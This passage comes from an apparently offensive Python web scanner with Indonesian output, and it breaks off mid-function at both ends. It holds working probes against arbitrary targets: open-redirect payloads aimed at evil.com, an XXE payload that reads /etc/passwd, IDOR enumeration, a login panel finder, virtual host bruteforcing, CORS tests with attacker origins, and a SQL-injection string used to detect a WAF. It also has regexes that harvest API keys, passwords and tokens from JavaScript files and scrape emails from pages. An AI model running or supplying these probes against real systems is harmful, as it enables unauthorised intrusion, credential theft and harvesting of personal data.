        for test_url in [target.rstrip("/")+"/"+payload.lstrip("?"), target.rstrip("/")+payload]:
            code, size, final, hdrs, body = probe(test_url, timeout=timeout)
            hits = [i for i in RCE_INDICATORS if i.lower() in body.lower()]
            if hits:
                print(f"  {C.RED}[!!!]{C.RESET} {C.BOLD}{C.RED}RCE POSSIBLE!{C.RESET} → {C.CYAN}{test_url[:70]}{C.RESET}")
                found.append(test_url)
                with results_lock:
                    results.append({"url":test_url,"code":code,"status":"RCE-INDICATOR","size":size,"final_url":final,"label":"rce"})
                break
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi RCE ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!!!] {len(found)} potensi RCE ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  OPEN REDIRECT PROBE
# ═══════════════════════════════════════════════════════════════════
REDIRECT_PAYLOADS = ["https://evil.com","//evil.com","////evil.com","http://evil.com"]
REDIRECT_PARAMS = ["?redirect=","?url=","?next=","?return=","?goto=","?redir=","?continue=","?back="]

def run_openredir(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[REDIR] Open Redirect Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for param in REDIRECT_PARAMS:
        for payload in REDIRECT_PAYLOADS:
            url = target.rstrip("/") + param + requests.utils.quote(payload)
            try:
                r = SESSION.get(url, timeout=timeout, verify=False, allow_redirects=False)
                loc = r.headers.get("Location","")
                if "evil.com" in loc or "evil.com" in r.text.lower():
                    print(f"  {C.YELLOW}[!]{C.RESET} {C.BOLD}OPEN REDIRECT{C.RESET} → {C.CYAN}{url[:70]}{C.RESET}")
                    found.append(url)
                    with results_lock:
                        results.append({"url":url,"code":r.status_code,"status":"OPEN-REDIRECT","size":0,"final_url":loc,"label":"openredir"})
                    break
            except Exception:
                pass
    if not found:
        print(f"  {C.DIM}Tidak ada open redirect ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.YELLOW}[!] {len(found)} open redirect ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  XXE PROBE
# ═══════════════════════════════════════════════════════════════════
XXE_PAYLOAD = '<?xml version="1.0"?><!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
XXE_ENDPOINTS = ["/api/","/upload","/import","/parse","/xml","/soap"]
XXE_INDICATORS = ["root:x:","[boot loader]","localhost"]

def run_xxe(target, timeout=5):
    print(f"\n  {C.PINK}{C.BOLD}[XXE] XML External Entity Probe → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for ep in XXE_ENDPOINTS:
        url = target.rstrip("/") + ep
        try:
            r = SESSION.post(url, data=XXE_PAYLOAD,
                headers={"Content-Type":"application/xml"}, timeout=timeout, verify=False)
            hits = [i for i in XXE_INDICATORS if i in r.text]
            if hits:
                print(f"  {C.PINK}[!]{C.RESET} {C.BOLD}XXE TRIGGER{C.RESET} → {C.CYAN}{url}{C.RESET}")
                found.append(url)
                with results_lock:
                    results.append({"url":url,"code":r.status_code,"status":"XXE-TRIGGER","size":len(r.content),"final_url":url,"label":"xxe"})
            else:
                print(f"  {C.DIM}[-] POST {url}{C.RESET}")
        except Exception:
            pass
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi XXE ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.PINK}[!] {len(found)} potensi XXE ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  IDOR PROBE
# ═══════════════════════════════════════════════════════════════════
IDOR_ENDPOINTS = [
    "/api/users/{id}","/api/user/{id}","/api/account/{id}","/api/profile/{id}",
    "/api/order/{id}","/api/v1/users/{id}","/api/v2/users/{id}",
    "/user/{id}","/profile/{id}","/account/{id}","/admin/user/{id}",
]

def run_idor(target, timeout=5):
    print(f"\n  {C.BLUE}{C.BOLD}[IDOR] Insecure Direct Object Reference → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for ep_template in IDOR_ENDPOINTS:
        sizes = []
        for id_val in [0, 1, 2]:
            url = target.rstrip("/") + ep_template.replace("{id}", str(id_val))
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if code and code != 404:
                col, _ = status_color(code)
                print(f"  {col}[{code}]{C.RESET} {url[:65]}  {C.DIM}({size}B){C.RESET}")
                sizes.append(size)
                with results_lock:
                    results.append({"url":url,"code":code,"status":"IDOR-CANDIDATE","size":size,"final_url":final,"label":"idor"})
        if len(set(sizes)) >= 2:
            print(f"  {C.YELLOW}[!] IDOR potensial: {ep_template}{C.RESET}")
            found.append(ep_template)
    if not found:
        print(f"  {C.DIM}Tidak ada indikasi IDOR ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.YELLOW}[!] {len(found)} endpoint IDOR potensial!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  FILE UPLOAD SCAN
# ═══════════════════════════════════════════════════════════════════
UPLOAD_ENDPOINTS = [
    "/upload","/upload.php","/file-upload","/fileupload","/api/upload",
    "/api/v1/upload","/api/file","/media/upload","/admin/upload",
    "/files/upload","/attachments","/import","/profile/avatar",
    "/wp-admin/media-upload.php","/wp-json/wp/v2/media",
]

def run_upload(target, timeout=5):
    print(f"\n  {C.CYAN}{C.BOLD}[UPLOAD] File Upload Endpoint Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for ep in UPLOAD_ENDPOINTS:
        url = target.rstrip("/") + ep
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code and code not in (404, None):
            col, stat = status_color(code)
            print(f"  {col}[{code}]{C.RESET} {url:<60}  {C.DIM}{size}B{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"UPLOAD-EP","size":size,"final_url":final,"label":"upload"})
    if not found:
        print(f"  {C.DIM}Tidak ada endpoint upload ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.CYAN}[+] {len(found)} endpoint upload ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  LOGIN PANEL FINDER
# ═══════════════════════════════════════════════════════════════════
LOGIN_PATHS = [
    "/login","/admin","/admin/login","/administrator","/wp-login.php","/wp-admin",
    "/user/login","/auth/login","/signin","/sign-in","/account/login",
    "/panel","/cpanel","/dashboard","/manager","/admin/index.php",
    "/login.php","/login.html","/login.aspx","/portal","/secure/login",
    "/phpmyadmin","/pma","/myadmin","/webmail","/superadmin","/backend",
]
LOGIN_INDICATORS = ["password","username","login","sign in","forgot password","remember me"]

def run_login_finder(target, timeout=5):
    print(f"\n  {C.GREEN}{C.BOLD}[LOGIN] Login Panel Finder → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    found = []
    for path in LOGIN_PATHS:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code and code not in (404, None):
            is_login = any(ind in body.lower() for ind in LOGIN_INDICATORS)
            tag = f"{C.GREEN}[LOGIN PAGE]{C.RESET}" if is_login else f"{C.DIM}[exists]{C.RESET}"
            col, _ = status_color(code)
            print(f"  {col}[{code}]{C.RESET} {tag} {url:<55}  {C.DIM}{size}B{C.RESET}")
            found.append(url)
            with results_lock:
                results.append({"url":url,"code":code,"status":"LOGIN-PANEL" if is_login else "ADMIN-PATH","size":size,"final_url":final,"label":"login_bf"})
    if not found:
        print(f"  {C.DIM}Tidak ada halaman login ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.GREEN}[+] {len(found)} panel ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  WHOIS LOOKUP
# ═══════════════════════════════════════════════════════════════════
def run_whois(target, timeout=5):
    print(f"\n  {C.CYAN}{C.BOLD}[WHOIS] Domain Lookup → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    domain = parsed.hostname or target
    try:
        url = f"https://rdap.org/domain/{domain}"
        code, size, final, hdrs, body = probe(url, timeout=10)
        if code == 200:
            data = json.loads(body)
            print(f"  {C.BOLD}  Domain  :{C.RESET} {C.CYAN}{data.get('ldhName','?')}{C.RESET}")
            print(f"  {C.BOLD}  Status  :{C.RESET} {C.YELLOW}{', '.join(data.get('status',[]))}{C.RESET}")
            events = {e['eventAction']:e['eventDate'] for e in data.get('events',[])}
            print(f"  {C.BOLD}  Reg     :{C.RESET} {C.DIM}{events.get('registration','?')}{C.RESET}")
            print(f"  {C.BOLD}  Expires :{C.RESET} {C.DIM}{events.get('expiration','?')}{C.RESET}")
            with results_lock:
                results.append({"url":domain,"code":200,"status":"WHOIS-OK","size":size,"final_url":domain,"label":"whois"})
        else:
            print(f"  {C.RED}[!] RDAP query gagal (HTTP {code}){C.RESET}")
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  DNS RECORDS LOOKUP
# ═══════════════════════════════════════════════════════════════════
DNS_TYPES = ["A","AAAA","MX","NS","TXT","CNAME","SOA","CAA"]

def run_dns(target, timeout=5):
    print(f"\n  {C.BLUE}{C.BOLD}[DNS] DNS Records Lookup → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    domain = parsed.hostname or target
    for rtype in DNS_TYPES:
        try:
            url = f"https://dns.google/resolve?name={domain}&type={rtype}"
            code, size, final, hdrs, body = probe(url, timeout=timeout)
            if code == 200:
                data = json.loads(body)
                answers = data.get("Answer", [])
                if answers:
                    print(f"\n  {C.YELLOW}{C.BOLD}  [{rtype}]{C.RESET}")
                    for ans in answers:
                        print(f"    {C.GREEN}→{C.RESET} {C.DIM}{ans.get('data','?')}{C.RESET}")
                        with results_lock:
                            results.append({"url":domain,"code":0,"status":f"DNS-{rtype}: {ans.get('data','')}","size":0,"final_url":domain,"label":"dns"})
        except Exception:
            pass

# ═══════════════════════════════════════════════════════════════════
#  IP INFO & GEOLOCATION
# ═══════════════════════════════════════════════════════════════════
def run_ip_info(target, timeout=5):
    print(f"\n  {C.GREEN}{C.BOLD}[IP INFO] IP & Geolocation → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    host = parsed.hostname or target
    try:
        ip = socket.gethostbyname(host)
        print(f"  {C.BOLD}  Host  :{C.RESET} {C.CYAN}{host}{C.RESET}")
        print(f"  {C.BOLD}  IP    :{C.RESET} {C.YELLOW}{ip}{C.RESET}")
        code, size, final, hdrs, body = probe(f"https://ipapi.co/{ip}/json/", timeout=timeout)
        if code == 200:
            data = json.loads(body)
            for k, v in [("Country",data.get("country_name","?")),("City",data.get("city","?")),
                         ("ISP",data.get("org","?")),("ASN",data.get("asn","?")),("Timezone",data.get("timezone","?"))]:
                print(f"  {C.BOLD}  {k:<10}:{C.RESET} {C.DIM}{v}{C.RESET}")
            with results_lock:
                results.append({"url":host,"code":0,"status":f"IP:{ip} | {data.get('country_name','?')}","size":0,"final_url":host,"label":"ip_info"})
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  ROBOTS.TXT & SITEMAP
# ═══════════════════════════════════════════════════════════════════
def run_robots(target, timeout=5):
    print(f"\n  {C.WHITE}{C.BOLD}[ROBOTS] Robots.txt & Sitemap → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    for path in ["/robots.txt","/sitemap.xml","/sitemap_index.xml"]:
        url = target.rstrip("/") + path
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200:
            print(f"\n  {C.GREEN}[✓]{C.RESET} {C.BOLD}{url}{C.RESET}  {C.DIM}({size}B){C.RESET}")
            for line in body.strip().split("\n")[:25]:
                line = line.strip()
                if not line: continue
                col = C.RED if "disallow" in line.lower() else (C.GREEN if "allow" in line.lower() else C.DIM)
                print(f"    {col}  {line}{C.RESET}")
            with results_lock:
                results.append({"url":url,"code":code,"status":"ROBOTS-FOUND","size":size,"final_url":final,"label":"robots"})
        else:
            print(f"  {C.DIM}[-] {path} → {code}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  SSL/TLS CERTIFICATE INFO
# ═══════════════════════════════════════════════════════════════════
def run_ssl(target, timeout=5):
    print(f"\n  {C.GREEN}{C.BOLD}[SSL] Certificate Info → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    import ssl as ssl_lib
    parsed = urlparse(target if "://" in target else "https://"+target)
    host = parsed.hostname or target
    port = parsed.port or 443
    try:
        ctx = ssl_lib.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl_lib.CERT_NONE
        with ctx.wrap_socket(socket.create_connection((host, port), timeout=timeout), server_hostname=host) as s:
            cert = s.getpeercert()
            print(f"  {C.BOLD}  TLS Version :{C.RESET} {C.CYAN}{s.version()}{C.RESET}")
            print(f"  {C.BOLD}  Cipher      :{C.RESET} {C.DIM}{s.cipher()[0] if s.cipher() else '?'}{C.RESET}")
            if cert:
                subj = dict(x[0] for x in cert.get('subject',[]))
                iss  = dict(x[0] for x in cert.get('issuer',[]))
                print(f"  {C.BOLD}  Subject CN  :{C.RESET} {C.YELLOW}{subj.get('commonName','?')}{C.RESET}")
                print(f"  {C.BOLD}  Issuer      :{C.RESET} {C.DIM}{iss.get('organizationName','?')}{C.RESET}")
                print(f"  {C.BOLD}  Valid Until :{C.RESET} {C.DIM}{cert.get('notAfter','?')}{C.RESET}")
                sans = cert.get('subjectAltName',[])
                if sans:
                    print(f"  {C.BOLD}  SANs        :{C.RESET}")
                    for stype, sval in sans[:8]:
                        print(f"    {C.DIM}  {stype}: {sval}{C.RESET}")
            with results_lock:
                results.append({"url":f"https://{host}","code":0,"status":f"SSL: {s.version()}","size":0,"final_url":f"https://{host}","label":"ssl"})
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  HTTP METHODS SCAN
# ═══════════════════════════════════════════════════════════════════
DANGEROUS_METHODS = ["PUT","DELETE","PATCH","OPTIONS","TRACE","CONNECT","HEAD","PROPFIND","MKCOL"]

def run_http_methods(target, timeout=5):
    print(f"\n  {C.ORANGE}{C.BOLD}[METHODS] HTTP Methods Scan → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    for method in DANGEROUS_METHODS:
        try:
            r = SESSION.request(method, target, timeout=timeout, verify=False, allow_redirects=False)
            col, stat = status_color(r.status_code)
            dangerous = method in ("PUT","DELETE","TRACE","PROPFIND","MKCOL")
            flag = f"  {C.RED}← DANGEROUS!{C.RESET}" if dangerous and r.status_code not in (405,501,403) else ""
            print(f"  {col}[{r.status_code}]{C.RESET} {C.BOLD}{method:<10}{C.RESET} {C.DIM}{stat}{C.RESET}{flag}")
            if dangerous and r.status_code not in (405,501,403):
                with results_lock:
                    results.append({"url":target,"code":r.status_code,"status":f"METHOD-ALLOWED: {method}","size":0,"final_url":target,"label":"http_meth"})
        except Exception:
            print(f"  {C.DIM}[ERR] {method:<10}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  CORS MISCONFIGURATION
# ═══════════════════════════════════════════════════════════════════
def run_cors(target, timeout=5):
    print(f"\n  {C.TEAL}{C.BOLD}[CORS] CORS Misconfiguration Check → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    test_origins = ["https://evil.com","null","https://attacker.com"]
    found = []
    for origin in test_origins:
        try:
            r = SESSION.get(target, timeout=timeout, verify=False, headers={"Origin": origin})
            acao = r.headers.get("Access-Control-Allow-Origin","")
            acac = r.headers.get("Access-Control-Allow-Credentials","")
            if acao == "*":
                print(f"  {C.YELLOW}[~]{C.RESET} Wildcard CORS (*) — origin: {origin}")
                found.append(("wildcard", origin))
            elif acao == origin or acao == "null":
                cred = f"  {C.RED}+ Credentials: {acac}{C.RESET}" if acac.lower()=="true" else ""
                print(f"  {C.RED}[!]{C.RESET} {C.BOLD}CORS REFLECTED{C.RESET} — '{origin}' diterima!{cred}")
                found.append(("reflected", origin))
                with results_lock:
                    results.append({"url":target,"code":r.status_code,"status":f"CORS-MISCONFIG: {origin}","size":0,"final_url":target,"label":"cors"})
            else:
                print(f"  {C.DIM}[-] {origin} → ACAO: {acao or 'none'}{C.RESET}")
        except Exception:
            pass
    if not found:
        print(f"\n  {C.DIM}Tidak ada CORS misconfiguration ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.RED}[!] {len(found)} CORS issue ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  COOKIE SECURITY AUDIT
# ═══════════════════════════════════════════════════════════════════
def run_cookie(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[COOKIE] Cookie Security Audit → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    try:
        r = SESSION.get(target, timeout=timeout, verify=False)
        raw_sc = r.headers.get("Set-Cookie","")
        if not r.cookies and not raw_sc:
            print(f"  {C.DIM}Tidak ada cookie ditemukan.{C.RESET}"); return
        for cookie in r.cookies:
            print(f"\n  {C.CYAN}{C.BOLD}  🍪 {cookie.name}{C.RESET}")
            for flag, present in [("Secure","secure" in raw_sc.lower()),("HttpOnly","httponly" in raw_sc.lower()),("SameSite","samesite" in raw_sc.lower())]:
                icon = f"{C.GREEN}✓" if present else f"{C.RED}✗"
                print(f"    {icon}{C.RESET} {flag}")
            with results_lock:
                results.append({"url":target,"code":r.status_code,"status":f"COOKIE: {cookie.name}","size":0,"final_url":target,"label":"cookie"})
    except Exception as e:
        print(f"  {C.RED}[!] Error: {e}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  REDIRECT CHAIN TRACER
# ═══════════════════════════════════════════════════════════════════
def run_redirect_trace(target, timeout=5):
    print(f"\n  {C.PURPLE}{C.BOLD}[REDIRECT] Redirect Chain Tracer → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    url = target
    chain = []
    for i in range(12):
        try:
            r = SESSION.get(url, timeout=timeout, verify=False, allow_redirects=False)
            code = r.status_code
            col, _ = status_color(code)
            loc = r.headers.get("Location","")
            print(f"  {C.DIM}[{i+1}]{C.RESET} {col}[{code}]{C.RESET} {url[:65]}")
            chain.append((code, url))
            with results_lock:
                results.append({"url":url,"code":code,"status":f"REDIRECT-HOP-{i+1}","size":0,"final_url":loc or url,"label":"redirect"})
            if code not in (301,302,303,307,308) or not loc: break
            if not loc.startswith("http"):
                parsed = urlparse(url)
                loc = f"{parsed.scheme}://{parsed.netloc}{loc}"
            url = loc
        except Exception as e:
            print(f"  {C.RED}[!] Error: {e}{C.RESET}"); break
    print(f"\n  {C.DIM}Total hops: {len(chain)}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  WAF DETECTION
# ═══════════════════════════════════════════════════════════════════
WAF_SIGNATURES = {
    "Cloudflare":  [("header","server","cloudflare"),("header","cf-ray","")],
    "Akamai":      [("header","x-akamai-transformed","")],
    "Sucuri":      [("header","x-sucuri-id",""),("body","sucuri website firewall")],
    "ModSecurity": [("header","server","mod_security")],
    "Imperva":     [("header","x-iinfo",""),("body","incapsula incident id")],
    "Wordfence":   [("body","wordfence"),("body","generated by wordfence")],
    "AWS WAF":     [("body","request blocked")],
}

def run_waf(target, timeout=5):
    print(f"\n  {C.RED}{C.BOLD}[WAF] WAF Detection → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    code2, _, _, hdrs2, body2 = probe(target.rstrip("/")+"/'?id=1 OR 1=1--", timeout=timeout)
    detected = {}
    for waf, sigs in WAF_SIGNATURES.items():
        for sig in sigs:
            for h, b in [(hdrs,body),(hdrs2,body2)]:
                hl = {k.lower():v.lower() for k,v in h.items()}
                if sig[0]=="header":
                    hv = hl.get(sig[1],"")
                    if (sig[2]=="" and hv) or (sig[2] and sig[2] in hv):
                        detected[waf] = hv or "detected"; break
                elif sig[0]=="body" and sig[1].lower() in b.lower():
                    detected[waf] = "body match"; break
    if code2 and code and code2 != code and code2 in (403,406,429,503):
        print(f"  {C.YELLOW}[~]{C.RESET} Status berubah dengan payload: {code} → {code2}")
    if detected:
        for waf, val in detected.items():
            print(f"  {C.RED}  ✓{C.RESET} {C.BOLD}{waf:<20}{C.RESET} {C.DIM}{val}{C.RESET}")
            with results_lock:
                results.append({"url":target,"code":0,"status":f"WAF: {waf}","size":0,"final_url":target,"label":"waf"})
    else:
        print(f"  {C.DIM}Tidak ada WAF terdeteksi.{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  VIRTUAL HOST BRUTEFORCE
# ═══════════════════════════════════════════════════════════════════
VHOST_WORDLIST = [
    "dev","staging","test","beta","api","admin","portal","mail","vpn","internal",
    "intranet","jenkins","gitlab","jira","dashboard","monitor","shop","blog",
    "support","docs","wiki","cdn","static","media","backup","old","new","v2",
    "app","mobile","m","secure","login","auth","sso","account","preprod","uat",
]

def run_vhost(target, timeout=5):
    print(f"\n  {C.CYAN}{C.BOLD}[VHOST] Virtual Host Bruteforce → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    parsed = urlparse(target if "://" in target else "http://"+target)
    base = parsed.hostname or target
    proto = parsed.scheme or "http"
    code_base, size_base, _, _, _ = probe(target, timeout=timeout)
    found = []
    for vhost in VHOST_WORDLIST:
        fqdn = f"{vhost}.{base}"
        try:
            r = SESSION.get(f"{proto}://{base}", timeout=timeout, verify=False, headers={"Host": fqdn})
            size = len(r.content)
            if r.status_code != code_base or abs(size - size_base) > 200:
                col, _ = status_color(r.status_code)
                print(f"  {col}[{r.status_code}]{C.RESET} {C.BOLD}{fqdn:<40}{C.RESET}  {C.GREEN}← DIFFERENT{C.RESET}")
                found.append(fqdn)
                with results_lock:
                    results.append({"url":fqdn,"code":r.status_code,"status":"VHOST-FOUND","size":size,"final_url":fqdn,"label":"vhost"})
            else:
                print(f"  {C.DIM}[-] {fqdn}{C.RESET}")
        except Exception:
            pass
    if not found:
        print(f"\n  {C.DIM}Tidak ada vhost berbeda ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.GREEN}[+] {len(found)} vhost potensial!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  JAVASCRIPT FILE SCANNER
# ═══════════════════════════════════════════════════════════════════
JS_SECRET_PATTERNS = [
    (r'api[_-]?key[\s]*[=:]\s*["\'](\S{8,})["\']', "API Key"),
    (r'secret[\s]*[=:]\s*["\'](\S{8,})["\']', "Secret"),
    (r'password[\s]*[=:]\s*["\'](\S{6,})["\']', "Password"),
    (r'token[\s]*[=:]\s*["\'](\S{10,})["\']', "Token"),
    (r'"/(api/[a-zA-Z0-9/_-]+)"', "API Path"),
]

def run_js_scan(target, timeout=5):
    print(f"\n  {C.YELLOW}{C.BOLD}[JS] JavaScript Scanner → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    if not body:
        print(f"  {C.RED}[!] Tidak bisa akses target{C.RESET}"); return
    js_urls = list(set(re.findall(r'src=["\']([^"\']*\.js[^"\']*)["\'] ', body, re.I)))
    print(f"  {C.DIM}Ditemukan {len(js_urls)} file JS{C.RESET}\n")
    for js in js_urls[:15]:
        if not js.startswith("http"):
            js = target.rstrip("/") + "/" + js.lstrip("/")
        print(f"  {C.CYAN}[JS]{C.RESET} {js[:70]}")
        jcode, jsize, _, _, jbody = probe(js, timeout=timeout)
        if jcode == 200 and jbody:
            for pattern, label in JS_SECRET_PATTERNS:
                matches = re.findall(pattern, jbody, re.I)
                if matches:
                    print(f"      {C.RED}[!]{C.RESET} {label}: {C.DIM}{str(matches[0])[:50]}{C.RESET}")
                    with results_lock:
                        results.append({"url":js,"code":jcode,"status":f"JS-SECRET: {label}","size":jsize,"final_url":js,"label":"js_scan"})

# ═══════════════════════════════════════════════════════════════════
#  EMAIL LEAK FINDER
# ═══════════════════════════════════════════════════════════════════
def run_email_leak(target, timeout=5):
    print(f"\n  {C.PINK}{C.BOLD}[EMAIL] Email Leak Finder → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    urls = [target, target.rstrip("/")+"/contact", target.rstrip("/")+"/about"]
    all_emails = set()
    for url in urls:
        code, size, final, hdrs, body = probe(url, timeout=timeout)
        if code == 200:
            emails = set(re.findall(r'[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}', body))
            if emails:
                print(f"\n  {C.GREEN}[+]{C.RESET} {url}")
                for email in emails:
                    print(f"      {C.YELLOW}→{C.RESET} {email}")
                    all_emails.add(email)
                    with results_lock:
                        results.append({"url":url,"code":code,"status":f"EMAIL: {email}","size":size,"final_url":final,"label":"email_leak"})
    if not all_emails:
        print(f"  {C.DIM}Tidak ada email ditemukan.{C.RESET}")
    else:
        print(f"\n  {C.GREEN}[+] Total {len(all_emails)} email ditemukan!{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  HTML COMMENT SCANNER
# ═══════════════════════════════════════════════════════════════════
def run_comment_scan(target, timeout=5):
    print(f"\n  {C.DIM}{C.BOLD}[COMMENT] HTML Comment Scanner → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    if not body:
        print(f"  {C.RED}[!] Tidak bisa akses target{C.RESET}"); return
    comments = re.findall(r'<!--(.*?)-->', body, re.DOTALL)
    sensitive_kw = ["password","todo","fixme","debug","secret","api","key","token","admin","credential","private"]
    flagged = 0
    for i, c in enumerate(comments):
        c = c.strip()
        if not c or len(c)<3: continue
        hits = [kw for kw in sensitive_kw if kw in c.lower()]
        if hits:
            flagged += 1
            print(f"  {C.RED}[!]{C.RESET} {C.BOLD}Sensitif [{', '.join(hits)}]:{C.RESET}")
            print(f"      {C.DIM}{c[:100]}{C.RESET}")
            with results_lock:
                results.append({"url":target,"code":code,"status":f"COMMENT: {c[:50]}","size":size,"final_url":final,"label":"comment"})
        else:
            print(f"  {C.DIM}[{i+1}] {c[:80]}{C.RESET}")
    print(f"\n  {C.DIM}Total komentar: {len(comments)} | Sensitif: {flagged}{C.RESET}")

# ═══════════════════════════════════════════════════════════════════
#  FORM & INPUT SCANNER
# ═══════════════════════════════════════════════════════════════════
def run_form_scan(target, timeout=5):
    print(f"\n  {C.BLUE}{C.BOLD}[FORM] Form & Input Scanner → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    if not body:
        print(f"  {C.RED}[!] Tidak bisa akses target{C.RESET}"); return
    forms = re.findall(r'<form[^>]*>(.*?)</form>', body, re.DOTALL|re.I)
    print(f"  {C.DIM}Total form: {len(forms)}{C.RESET}\n")
    for i, fb in enumerate(forms, 1):
        action = re.search(r'action=["\']([^"\']*)["\']', fb, re.I)
        method = re.search(r'method=["\']([^"\']*)["\']', fb, re.I)
        inputs = re.findall(r'<input[^>]*>', fb, re.I)
        av = action.group(1) if action else "(none)"
        mv = method.group(1).upper() if method else "GET"
        print(f"  {C.CYAN}[Form {i}]{C.RESET}  Action: {C.YELLOW}{av}{C.RESET}  Method: {C.GREEN}{mv}{C.RESET}")
        for inp in inputs:
            nm = re.search(r'name=["\']([^"\']*)["\'] ', inp, re.I)
            tp = re.search(r'type=["\']([^"\']*)["\'] ', inp, re.I)
            n = nm.group(1) if nm else "?"
            t = tp.group(1) if tp else "text"
            flag = f"  {C.RED}← PASSWORD!{C.RESET}" if t.lower()=="password" else ""
            print(f"    {C.DIM}  input: name={n} type={t}{C.RESET}{flag}")
        with results_lock:
            results.append({"url":target,"code":code,"status":f"FORM: {av} [{mv}]","size":size,"final_url":final,"label":"form_scan"})

# ═══════════════════════════════════════════════════════════════════
#  EXTERNAL LINK SCANNER
# ═══════════════════════════════════════════════════════════════════
def run_link_scan(target, timeout=5):
    print(f"\n  {C.TEAL}{C.BOLD}[LINKS] External Link Scanner → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    if not body:
        print(f"  {C.RED}[!] Tidak bisa akses target{C.RESET}"); return
    base = (urlparse(target).hostname) or ""
    all_links = re.findall(r'href=["\']([^"\']+)["\']', body, re.I)
    internal, external = [], []
    for link in all_links:
        if link.startswith("http"):
            lp = urlparse(link)
            (external if lp.hostname and base and base not in lp.hostname else internal).append(link)
        elif link.startswith("/"):
            internal.append(link)
    print(f"  {C.GREEN}Internal: {len(internal)}{C.RESET}  {C.YELLOW}External: {len(external)}{C.RESET}\n")
    if external:
        print(f"  {C.YELLOW}{C.BOLD}External Links:{C.RESET}")
        for l in list(set(external))[:20]:
            print(f"    {C.DIM}→ {l[:80]}{C.RESET}")
            with results_lock:
                results.append({"url":l,"code":0,"status":"EXT-LINK","size":0,"final_url":l,"label":"link_scan"})

# ═══════════════════════════════════════════════════════════════════
#  META TAG SCANNER
# ═══════════════════════════════════════════════════════════════════
def run_meta_scan(target, timeout=5):
    print(f"\n  {C.WHITE}{C.BOLD}[META] Meta Tag Scanner → {target}{C.RESET}")
    print(f"  {C.DIM}{'─'*70}{C.RESET}")
    code, size, final, hdrs, body = probe(target, timeout=timeout)
    if not body:
        print(f"  {C.RED}[!] Tidak bisa akses target{C.RESET}"); return
    title = re.search(r'<title[^>]*>(.*?)</title>', body, re.I|re.DOTALL)
